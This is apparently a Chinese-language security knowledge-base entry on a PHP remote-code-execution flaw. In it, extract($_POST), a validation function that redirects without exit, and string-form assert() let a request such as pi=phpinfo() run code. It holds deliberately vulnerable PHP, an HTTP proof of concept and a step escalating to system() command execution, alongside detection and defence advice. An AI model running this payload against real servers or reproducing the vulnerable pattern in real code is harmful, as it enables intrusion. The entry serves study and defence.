---
id: web-php-rce-extract-assert-missing-exit
title: extract($_POST) + 校验函数 goAway() 未 exit：assert("(int)$pi == 3") 字符串仍在执行，pi=phpinfo() 直接忽略校验执行代码
type: scenario
domain: web
path: web/php/rce
technique: extract-post-assert-string-missing-exit-code-exec
tags:
- php
- extract
- assert
- missing-exit
- code-execution
- variable-override
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:55:28+08:00'
  notes: 已对照原文与图片核对 extract、goAway 无 exit 与 assert 字符串求值；未实测
url: /docs/web/php/rce/web-php-rce-extract-assert-missing-exit/
draft: false
kb_aliases:
- goAway 没有 exit
- assert 字符串执行
- extract 变量覆盖 assert
- 未 exit 导致校验失效
---

## 一句话结论

代码 `extract($_POST);` 后用 `if (!isset($pi) || !is_numeric($pi)) { goAway(); }` 校验参数，而 `goAway()` 只 `error_log` + `header('Location: /error/')`，没有 `exit`；流程继续执行 `assert("(int)$pi == 3")`。提交 `pi=phpinfo()` 时 `is_numeric` 为假走 goAway（无退出），随后 assert 把字符串当代码求值，`phpinfo()` 执行。

## 原理

- `extract($_POST)` 把请求参数注册为同名变量，`$pi` 完全可控且类型为字符串。
- `goAway()` 内没有 `exit/die`，`header()` 只发响应头，PHP 继续向下执行。
- `assert()` 在 PHP 5/7 中若参数是字符串，会按 PHP 代码求值（`assert("(int)$pi == 3")`），字符串由 `$pi` 拼接：`(int)phpinfo() == 3` 在求值过程中先执行 `phpinfo()`。
- 即使 `is_numeric` 拦截了普通数字以外的值，由于校验分支不终止，被拦截的值仍会流入 assert，等于校验形同虚设。
- 同类：`if (!preg_match(...)) { redirect(); }`、`ShowMsg()` 封装跳转但不 exit，后面继续使用危险函数。

## 触发条件

- 参数通过 `extract`/`$$` 注册为变量，且随后用于 `assert`（字符串形式）、`eval` 等动态执行点。
- 非法分支只做日志/跳转，没有 `exit`/`die`。
- PHP 5/7（assert 字符串求值默认启用；PHP 7.2+ 需 `zend.assertions=1`，PHP 8 移除字符串 assert）。

## 利用步骤

1. 发送 `pi=phpinfo()`：`is_numeric('phpinfo()')` 为假，进入 goAway() 但未退出。
2. 流程继续到 `assert("(int)phpinfo() == 3")`，assert 求值执行 phpinfo。
3. 将 `phpinfo()` 换成 `system($_POST['c'])` 等执行命令；注意表达式上下文与返回值。

## PoC

```php
extract($_POST);
function goAway() {
  error_log("Hacking attempt.");
  header('Location: /error/');   // 没有 exit
}
if (!isset($pi) || !is_numeric($pi)) { goAway(); }
if (!assert("(int)$pi == 3")) { echo "This is not pi."; } else { echo "This might be pi."; }
```

```http
POST / HTTP/1.1
Content-Type: application/x-www-form-urlencoded

pi=phpinfo()
```

响应返回 phpinfo 输出，证明 assert 字符串被执行。

## 变体与关联

- 变体：`assert($_POST['x'])` 直接执行；`preg_replace /e`、`create_function` 等动态求值点配合「校验后未退出」同样可绕过。
- 关联：安装/登录等流程中 `header` 后未 exit 形成的逻辑绕过；变量覆盖（extract/parse_str/${$k}）。
- 防御：所有「拒绝」分支统一 `exit`/抛异常；禁用 assert 字符串求值（`zend.assertions=-1`）；不要用 extract 注册请求变量。

## 检测与防御

- 检测：请求参数名与全局变量同名并携带代码/函数名；`goAway`/`redirect` 等封装函数缺少 exit；源码搜索 `assert(` 与 `extract(`。
- 防御：校验失败立即终止（`exit`）；用显式取参代替 extract；assert 只用于开发环境并禁止字符串形式；输入白名单。
